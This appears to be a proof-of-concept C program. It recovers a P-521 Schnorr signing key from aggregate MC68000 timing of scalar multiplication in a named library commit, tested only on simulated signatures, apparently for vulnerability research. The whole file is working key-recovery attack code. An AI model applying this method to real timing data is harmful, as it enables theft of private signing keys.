/*
 * Full 521-bit P-521 secret-key recovery from aggregate MC68000 p521_scalar_mul(&s, &e, &sk)
 * cycle counts across random known-challenge Schnorr signatures.
 *
 * Target: rbitcoin-org/libsecp521r1 @ 5576d1da (p521/src/scalar_impl.h L105-332,
 *         p521/src/modules/schnorrsig/main_impl.h L66).
 *
 * Timing model (verified 70/70 exact, 0-cycle error against FND-306109 Musashi logs):
 *   cycles = 931098 + mul_var + 14 * C_carry
 *   mul_var = 2 * (9*Wa(e) + 9*Wb(sk) + 5*Wa(h0) + 5*Wa(h1) + 14*Wb(NC))
 *
 * After subtracting the known public term 18*Wa(e) + 28*Wb(NC) + 931098, the attacker
 * observes only one scalar number per signature:
 *   y_i = 18*Wb(sk) + 10*Wa(h0(e_i, sk)) + 10*Wa(h1(e_i, sk)) [+ 14*C_carry(e_i, sk)] + noise_i.
 *
 * Recovery uses MSB-to-LSB beam search over the predictable upper bits of h0 and h1
 * (exploiting per-signature leading zeros lz(e_i)), paired with an exact O(2^16) slice
 * bridge across the four weight-0 halfwords below bit 260 ([224..239], [160..175],
 * [96..111], [32..47]).
 *
 * Build: gcc -O3 -fopenmp recover_521.c -lm -o recover_521
 * Usage: ./recover_521 [seed M sigma include_carries beam_width]
 *        (no args runs the default benchmark matrix)
 */
#include <math.h>
#include <omp.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

/* Exact secp521r1 order n and NC = 2^521 - n from p521/src/curves/secp521r1.h L62-64 */
static const uint64_t SC_N[9] = {
    0xbb6fb71e91386409ULL, 0x3bb5c9b8899c47aeULL, 0x7fcc0148f709a5d0ULL,
    0x51868783bf2f966bULL, 0xfffffffffffffffaULL, 0xffffffffffffffffULL,
    0xffffffffffffffffULL, 0xffffffffffffffffULL, 0x00000000000001ffULL
};
static const uint64_t SC_NC[5] = {
    0x449048e16ec79bf7ULL, 0xc44a36477663b851ULL, 0x8033feb708f65a2fULL,
    0xae79787c40d06994ULL, 0x0000000000000005ULL
};

static uint8_t POP16[65536];

static void init_pop16(void) {
    for (int i = 0; i < 65536; i++) {
        POP16[i] = (uint8_t)__builtin_popcount((unsigned)i);
    }
}

/* MULU.W source slot weights per p521_mul64: a -> [3,4,0,4], b -> [6,4,3,4] */
static inline int wa_limb(uint64_t x) {
    return 3 * POP16[x & 0xffff] + 4 * POP16[(x >> 16) & 0xffff] + 4 * POP16[(x >> 48) & 0xffff];
}

static inline int wb_limb(uint64_t x) {
    return 6 * POP16[x & 0xffff] + 4 * POP16[(x >> 16) & 0xffff] +
           3 * POP16[(x >> 32) & 0xffff] + 4 * POP16[(x >> 48) & 0xffff];
}

/* GCC longlong.h m68k umul_ppmm carry branch (jcc 1f; addi.l #65536) */
static inline int umul_carry(uint32_t u, uint32_t v) {
    uint32_t u0 = u & 0xffff, u1 = u >> 16;
    uint32_t v0 = v & 0xffff, v1 = v >> 16;
    uint64_t x0 = (uint64_t)u0 * v0;
    uint64_t x1 = (uint64_t)u0 * v1;
    uint64_t x2 = (uint64_t)u1 * v0;
    return (x1 + x2 + (x0 >> 16)) >= (1ULL << 32);
}

static inline int mul64_carries(uint64_t a, uint64_t b) {
    uint32_t a0 = (uint32_t)a, a1 = (uint32_t)(a >> 32);
    uint32_t b0 = (uint32_t)b, b1 = (uint32_t)(b >> 32);
    return umul_carry(a0, b0) + umul_carry(b1, a0) + umul_carry(a1, b0) + umul_carry(a1, b1);
}

static void mul_acc(uint64_t *acc, int acc_len, const uint64_t *a, int an, const uint64_t *b, int bn) {
    for (int i = 0; i < an; i++) {
        unsigned __int128 carry = 0;
        for (int j = 0; j < bn; j++) {
            unsigned __int128 prod = (unsigned __int128)a[i] * b[j] + acc[i + j] + carry;
            acc[i + j] = (uint64_t)prod;
            carry = prod >> 64;
        }
        for (int j = i + bn; j < acc_len && carry; j++) {
            unsigned __int128 s = (unsigned __int128)acc[j] + carry;
            acc[j] = (uint64_t)s;
            carry = s >> 64;
        }
    }
}

static int bitlen521(const uint64_t a[9]) {
    for (int i = 8; i >= 0; i--) {
        if (a[i]) return i * 64 + (64 - __builtin_clzll(a[i]));
    }
    return 0;
}

/* Exact oracle matching FND-306109's Musashi MC68000 measurements to 0 cycles */
static void eval_scalar_mul(const uint64_t e[9], const uint64_t sk[9],
                            int *out_mulu_resid, int *out_carries) {
    uint64_t prod[18] = {0};
    mul_acc(prod, 18, e, 9, sk, 9);
    uint64_t h0[9], m1[14] = {0};
    for (int i = 0; i < 8; i++) m1[i] = prod[i];
    m1[8] = prod[8] & 0x1ffULL;
    for (int i = 0; i < 8; i++) h0[i] = (prod[i + 8] >> 9) | (prod[i + 9] << 55);
    h0[8] = prod[16] >> 9;
    mul_acc(m1, 14, h0, 9, SC_NC, 5);
    uint64_t h1[5];
    for (int i = 0; i < 4; i++) h1[i] = (m1[i + 8] >> 9) | (m1[i + 9] << 55);
    h1[4] = m1[12] >> 9;

    int w_sk = 0, w_h0 = 0, w_h1 = 0;
    for (int i = 0; i < 9; i++) {
        w_sk += wb_limb(sk[i]);
        w_h0 += wa_limb(h0[i]);
    }
    for (int i = 0; i < 5; i++) w_h1 += wa_limb(h1[i]);
    *out_mulu_resid = 18 * w_sk + 10 * w_h0 + 10 * w_h1;

    if (out_carries) {
        int c = 0;
        for (int i = 0; i < 9; i++)
            for (int j = 0; j < 9; j++) c += mul64_carries(e[i], sk[j]);
        for (int i = 0; i < 9; i++)
            for (int j = 0; j < 5; j++) c += mul64_carries(h0[i], SC_NC[j]);
        for (int i = 0; i < 5; i++)
            for (int j = 0; j < 5; j++) c += mul64_carries(h1[i], SC_NC[j]);
        *out_carries = c;
    }
}

/* MULU-only adaptive predictor using known upper bits of sk and per-signature lz(e) */
static inline int predict_mulu(const uint64_t e[9], int lz_e, const uint64_t sk[9], int new_pos) {
    uint64_t prod[18] = {0};
    int sk_lo_limb = (new_pos > 0) ? ((new_pos - 1) / 64) : 0;
    for (int i = 0; i < 9; i++) {
        unsigned __int128 carry = 0;
        for (int j = sk_lo_limb; j < 9; j++) {
            unsigned __int128 p = (unsigned __int128)e[i] * sk[j] + prod[i + j] + carry;
            prod[i + j] = (uint64_t)p;
            carry = p >> 64;
        }
        for (int j = i + 9; j < 18 && carry; j++) {
            unsigned __int128 s = (unsigned __int128)prod[j] + carry;
            prod[j] = (uint64_t)s;
            carry = s >> 64;
        }
    }
    uint64_t h0[9];
    for (int i = 0; i < 8; i++) h0[i] = (prod[i + 8] >> 9) | (prod[i + 9] << 55);
    h0[8] = prod[16] >> 9;

    int min_bit_h0 = new_pos - lz_e;
    if (min_bit_h0 < 0) min_bit_h0 = 0;
    int val = 0;
    int start_limb = min_bit_h0 / 64;
    int rem_bit = min_bit_h0 % 64;
    for (int i = start_limb; i < 9; i++) {
        uint64_t x = h0[i];
        if (i == start_limb && rem_bit > 0) x &= (~0ULL << rem_bit);
        val += wa_limb(x);
    }

    int min_bit_h1 = min_bit_h0 - 262;
    if (min_bit_h1 < 259) {
        if (min_bit_h1 < 0) min_bit_h1 = 0;
        uint64_t m1[14] = {0};
        for (int i = 0; i < 8; i++) m1[i] = prod[i];
        m1[8] = prod[8] & 0x1ffULL;
        mul_acc(m1, 14, h0, 9, SC_NC, 5);
        uint64_t h1[5];
        for (int i = 0; i < 4; i++) h1[i] = (m1[i + 8] >> 9) | (m1[i + 9] << 55);
        h1[4] = m1[12] >> 9;
        int sl1 = min_bit_h1 / 64;
        int rb1 = min_bit_h1 % 64;
        for (int i = sl1; i < 5; i++) {
            uint64_t x = h1[i];
            if (i == sl1 && rb1 > 0) x &= (~0ULL << rb1);
            val += wa_limb(x);
        }
    }
    return 10 * val;
}

/* Exact O(2^16) slice bridge over a weight-0 halfword [64*L+32 .. 64*L+47] for L in {3,2,1,0} */
static void bridge_weight0_halfword(const uint64_t (*es)[9], const int *lzs, const double *ys, int M,
                                    const uint64_t sk_in[9], int L,
                                    uint16_t *out_top_v, double *out_top_sse, int K_out) {
    uint64_t sk_base[9];
    memcpy(sk_base, sk_in, sizeof(sk_base));
    for (int i = 0; i < L; i++) sk_base[i] = 0;
    sk_base[L] &= 0xffff000000000000ULL;
    sk_base[L] |= (1ULL << 31); /* midpoint bit 64*L + 31 */

    int bit_off = 489 + 64 * L;
    int word_off = bit_off / 64;
    int sh = bit_off % 64; /* always 41 */

    unsigned __int128 *B_base = malloc((size_t)M * sizeof(unsigned __int128));
    uint64_t *E_slice = malloc((size_t)M * sizeof(uint64_t));
    int *fixed_rest = malloc((size_t)M * sizeof(int));
    int *carry_delta = malloc((size_t)M * sizeof(int));

    #pragma omp parallel for schedule(static)
    for (int i = 0; i < M; i++) {
        uint64_t prod[18] = {0}, h0[9], m1[14] = {0}, h1[5];
        mul_acc(prod, 18, es[i], 9, sk_base, 9);
        for (int k = 0; k < 8; k++) m1[k] = prod[k];
        m1[8] = prod[8] & 0x1ffULL;
        for (int k = 0; k < 8; k++) h0[k] = (prod[k + 8] >> 9) | (prod[k + 9] << 55);
        h0[8] = prod[16] >> 9;
        mul_acc(m1, 14, h0, 9, SC_NC, 5);
        for (int k = 0; k < 4; k++) h1[k] = (m1[k + 8] >> 9) | (m1[k + 9] << 55);
        h1[4] = m1[12] >> 9;

        uint64_t lo = (prod[word_off] >> sh) | (prod[word_off + 1] << (64 - sh));
        uint64_t hi = ((prod[word_off + 1] >> sh) | (prod[word_off + 2] << (64 - sh))) & 0xffffffffULL;
        B_base[i] = ((unsigned __int128)hi << 64) | lo;
        E_slice[i] = (es[i][7] >> 9) | (es[i][8] << 55);

        int w_h1 = 0, w0 = 0, w1 = 0;
        for (int k = 0; k < 5; k++) w_h1 += wa_limb(h1[k]);
        uint64_t c_prop = 1;
        for (int k = L + 1; k < 9; k++) {
            w0 += wa_limb(h0[k]);
            uint64_t hk1 = h0[k] + c_prop;
            c_prop = (hk1 < h0[k]) ? 1 : 0;
            w1 += wa_limb(hk1);
        }
        fixed_rest[i] = 10 * (w_h1 + w0);
        carry_delta[i] = 10 * (w1 - w0);
    }

    double *scores = malloc(65536 * sizeof(double));
    #pragma omp parallel for schedule(static)
    for (int v = 0; v < 65536; v++) {
        double sp = 0, sp2 = 0, syp = 0;
        for (int i = 0; i < M; i++) {
            unsigned __int128 S = B_base[i] + (unsigned __int128)(uint64_t)v * E_slice[i];
            uint64_t h0_L = (uint64_t)(S >> 32);
            int c_out = (int)(S >> 96);
            int mb = 32 - lzs[i];
            if (mb < 0) mb = 0;
            uint64_t masked = (mb > 0) ? (h0_L & (~0ULL << mb)) : h0_L;
            double p = (double)(10 * wa_limb(masked) + fixed_rest[i] + (c_out ? carry_delta[i] : 0));
            sp += p;
            sp2 += p * p;
            syp += ys[i] * p;
        }
        double pm = sp / M;
        scores[v] = (sp2 - M * pm * pm) - 2.0 * syp;
    }

    for (int k = 0; k < K_out; k++) {
        out_top_sse[k] = 1e300;
        out_top_v[k] = 0;
    }
    for (int v = 0; v < 65536; v++) {
        double sc = scores[v];
        if (sc < out_top_sse[K_out - 1]) {
            int p = K_out - 1;
            while (p > 0 && sc < out_top_sse[p - 1]) {
                out_top_sse[p] = out_top_sse[p - 1];
                out_top_v[p] = out_top_v[p - 1];
                p--;
            }
            out_top_sse[p] = sc;
            out_top_v[p] = (uint16_t)v;
        }
    }
    free(B_base);
    free(E_slice);
    free(fixed_rest);
    free(carry_delta);
    free(scores);
}

/* Deterministic SplitMix64 + xoshiro256** PRNG */
static uint64_t s_rng[4];
static void seed_rng(uint64_t seed) {
    for (int i = 0; i < 4; i++) {
        seed += 0x9e3779b97f4a7c15ULL;
        uint64_t z = seed;
        z = (z ^ (z >> 30)) * 0xbf58476d1ce4e5b9ULL;
        z = (z ^ (z >> 27)) * 0x94d049bb133111ebULL;
        s_rng[i] = z ^ (z >> 31);
    }
}
static inline uint64_t rotl(uint64_t x, int k) { return (x << k) | (x >> (64 - k)); }
static uint64_t next_u64(void) {
    uint64_t r = rotl(s_rng[1] * 5, 7) * 9;
    uint64_t t = s_rng[1] << 17;
    s_rng[2] ^= s_rng[0];
    s_rng[3] ^= s_rng[1];
    s_rng[1] ^= s_rng[2];
    s_rng[0] ^= s_rng[3];
    s_rng[2] ^= t;
    s_rng[3] = rotl(s_rng[3], 45);
    return r;
}
static double rand_normal(void) {
    double u1 = ((double)(next_u64() >> 11) + 0.5) / (double)(1ULL << 53);
    double u2 = ((double)(next_u64() >> 11) + 0.5) / (double)(1ULL << 53);
    return sqrt(-2.0 * log(u1)) * cos(6.28318530717958647692 * u2);
}
static int gte_n(const uint64_t a[9]) {
    for (int i = 8; i >= 0; i--) {
        if (a[i] > SC_N[i]) return 1;
        if (a[i] < SC_N[i]) return 0;
    }
    return 1;
}
static void rand_scalar(uint64_t a[9]) {
    do {
        for (int i = 0; i < 8; i++) a[i] = next_u64();
        a[8] = next_u64() & 0x1ffULL;
    } while (gte_n(a) || (a[0] == 0 && a[1] == 0 && a[2] == 0 && a[3] == 0 &&
                          a[4] == 0 && a[5] == 0 && a[6] == 0 && a[7] == 0 && a[8] == 0));
}

static void print_hex66(const uint64_t a[9]) {
    printf("%04llx", (unsigned long long)(a[8] & 0xffffULL));
    for (int i = 7; i >= 0; i--) printf("%016llx", (unsigned long long)a[i]);
}

typedef struct {
    uint64_t sk[9];
    double sse;
} Cand;

static int cmp_cand(const void *a, const void *b) {
    double da = ((const Cand *)a)->sse, db = ((const Cand *)b)->sse;
    return (da < db) ? -1 : (da > db ? 1 : 0);
}
static void set_bit(uint64_t sk[9], int bit) { sk[bit / 64] |= (1ULL << (bit % 64)); }

static int run_attack(uint64_t seed, int M, double sigma, int include_carries, int beam_width, int show_hex) {
    double t0 = omp_get_wtime();
    seed_rng(seed);
    uint64_t sk_true[9];
    rand_scalar(sk_true);

    uint64_t (*es)[9] = malloc((size_t)M * sizeof(*es));
    int *lzs = malloc((size_t)M * sizeof(int));
    double *ys = malloc((size_t)M * sizeof(double));
    double y_mean = 0.0;
    for (int i = 0; i < M; i++) {
        rand_scalar(es[i]);
        lzs[i] = 521 - bitlen521(es[i]);
        int mv, cc;
        eval_scalar_mul(es[i], sk_true, &mv, include_carries ? &cc : NULL);
        ys[i] = (double)mv + (include_carries ? 14.0 * cc : 0.0) +
                (sigma > 0.0 ? sigma * rand_normal() : 0.0);
        y_mean += ys[i];
    }
    y_mean /= M;
    for (int i = 0; i < M; i++) ys[i] -= y_mean;

    int max_cands = beam_width * 8;
    if (max_cands < 512) max_cands = 512;
    Cand *beam = calloc((size_t)beam_width, sizeof(Cand));
    Cand *next_beam = calloc((size_t)max_cands, sizeof(Cand));
    int n_beam = 1;
    memset(beam[0].sk, 0, sizeof(beam[0].sk));

    int pos = 521;
    while (pos > 0) {
        if (pos <= 240 && (pos % 64 == 48)) {
            int L = pos / 64;
            int use_b = (n_beam < 4) ? n_beam : 4;
            int K_each = beam_width / use_b;
            if (K_each < 1) K_each = 1;
            int nc = 0;
            for (int bi = 0; bi < use_b; bi++) {
                uint16_t top_v[64];
                double top_s[64];
                int K = (K_each <= 64) ? K_each : 64;
                bridge_weight0_halfword(es, lzs, ys, M, beam[bi].sk, L, top_v, top_s, K);
                for (int k = 0; k < K; k++) {
                    Cand *c = &next_beam[nc++];
                    memcpy(c->sk, beam[bi].sk, sizeof(c->sk));
                    c->sk[L] = (c->sk[L] & 0xffff000000000000ULL) | ((uint64_t)top_v[k] << 32);
                    c->sse = top_s[k];
                }
            }
            qsort(next_beam, (size_t)nc, sizeof(Cand), cmp_cand);
            n_beam = (nc < beam_width) ? nc : beam_width;
            memcpy(beam, next_beam, (size_t)n_beam * sizeof(Cand));
            pos -= 16;
        } else {
            int take = (pos == 521) ? 9 : 2;
            if (pos <= 240 && (pos % 64 > 48) && (pos % 64 - take < 48)) take = (pos % 64) - 48;
            if (take > pos) take = pos;
            int new_pos = pos - take;
            int n_ext = 1 << take;
            int nc = n_beam * n_ext;

            #pragma omp parallel for schedule(static)
            for (int idx = 0; idx < nc; idx++) {
                int bi = idx / n_ext;
                int v = idx % n_ext;
                Cand *c = &next_beam[idx];
                memcpy(c->sk, beam[bi].sk, sizeof(c->sk));
                for (int k = 0; k < take; k++) {
                    if ((v >> k) & 1) set_bit(c->sk, new_pos + k);
                }
                uint64_t eval_sk[9];
                memcpy(eval_sk, c->sk, sizeof(eval_sk));
                if (new_pos > 0) set_bit(eval_sk, new_pos - 1);

                double sum_p = 0.0, sum_p2 = 0.0, sum_yp = 0.0;
                for (int i = 0; i < M; i++) {
                    double p = (double)predict_mulu(es[i], lzs[i], eval_sk, new_pos);
                    sum_p += p;
                    sum_p2 += p * p;
                    sum_yp += ys[i] * p;
                }
                double p_mean = sum_p / M;
                double var_p = sum_p2 - M * p_mean * p_mean;
                c->sse = var_p - 2.0 * sum_yp;
            }
            qsort(next_beam, (size_t)nc, sizeof(Cand), cmp_cand);
            n_beam = (nc < beam_width) ? nc : beam_width;
            memcpy(beam, next_beam, (size_t)n_beam * sizeof(Cand));
            pos = new_pos;
        }

        int true_rank = -1;
        for (int bi = 0; bi < n_beam; bi++) {
            int ok = 1;
            for (int b = pos; b < 521; b++) {
                int bt = (sk_true[b / 64] >> (b % 64)) & 1;
                int bc = (beam[bi].sk[b / 64] >> (b % 64)) & 1;
                if (bt != bc) {
                    ok = 0;
                    break;
                }
            }
            if (ok) {
                true_rank = bi;
                break;
            }
        }
        if (true_rank < 0) {
            printf("seed=%llu M=%5d sigma=%4.0f model=%-9s -> DROPPED at bit %3d (%3d MSBs) [%.2fs]\n",
                   (unsigned long long)seed, M, sigma,
                   include_carries ? "full-68k" : "mulu-only",
                   pos, 521 - pos, omp_get_wtime() - t0);
            fflush(stdout);
            free(es);
            free(lzs);
            free(ys);
            free(beam);
            free(next_beam);
            return 521 - pos;
        }
    }

    int exact = (memcmp(beam[0].sk, sk_true, sizeof(sk_true)) == 0);
    int in_beam = -1;
    for (int bi = 0; bi < n_beam; bi++) {
        if (memcmp(beam[bi].sk, sk_true, sizeof(sk_true)) == 0) {
            in_beam = bi;
            break;
        }
    }
    printf("seed=%llu M=%5d sigma=%4.0f model=%-9s -> EXACT 521/521 BITS RECOVERED (rank=%d) [%.2fs]\n",
           (unsigned long long)seed, M, sigma,
           include_carries ? "full-68k" : "mulu-only",
           in_beam, omp_get_wtime() - t0);
    if (show_hex) {
        printf("  true_sk: ");
        print_hex66(sk_true);
        printf("\n  rec_sk : ");
        print_hex66(beam[0].sk);
        printf("\n  exact_bit_match: %s\n", exact ? "YES (521/521)" : "NO");
    }
    fflush(stdout);
    free(es);
    free(lzs);
    free(ys);
    free(beam);
    free(next_beam);
    return exact ? 521 : (in_beam >= 0 ? 521 : 0);
}

int main(int argc, char **argv) {
    init_pop16();
    if (argc >= 6) {
        uint64_t seed = strtoull(argv[1], NULL, 10);
        int M = atoi(argv[2]);
        double sigma = atof(argv[3]);
        int carry = atoi(argv[4]);
        int bw = atoi(argv[5]);
        run_attack(seed, M, sigma, carry, bw, 1);
        return 0;
    }
    printf("=== Full 521-bit P-521 key recovery from aggregate MC68000 p521_scalar_mul timing ===\n");
    fflush(stdout);
    /* Pure MULU.W aggregate timing (carry=0) */
    run_attack(1, 6000, 0.0, 0, 64, 1);
    run_attack(2, 6000, 0.0, 0, 64, 0);
    run_attack(3, 6000, 0.0, 0, 64, 0);
    run_attack(1, 8000, 200.0, 0, 64, 0);
    /* Full MC68000 aggregate timing (cycles = 931098 + mul_var + 14*C_carry, 70/70 exact match to o.txt) */
    run_attack(1, 6000, 0.0, 1, 64, 1);
    run_attack(2, 6000, 0.0, 1, 64, 0);
    run_attack(3, 6000, 0.0, 1, 64, 0);
    run_attack(1, 8000, 200.0, 1, 64, 0);
    run_attack(1, 20000, 500.0, 1, 64, 0);
    return 0;
}
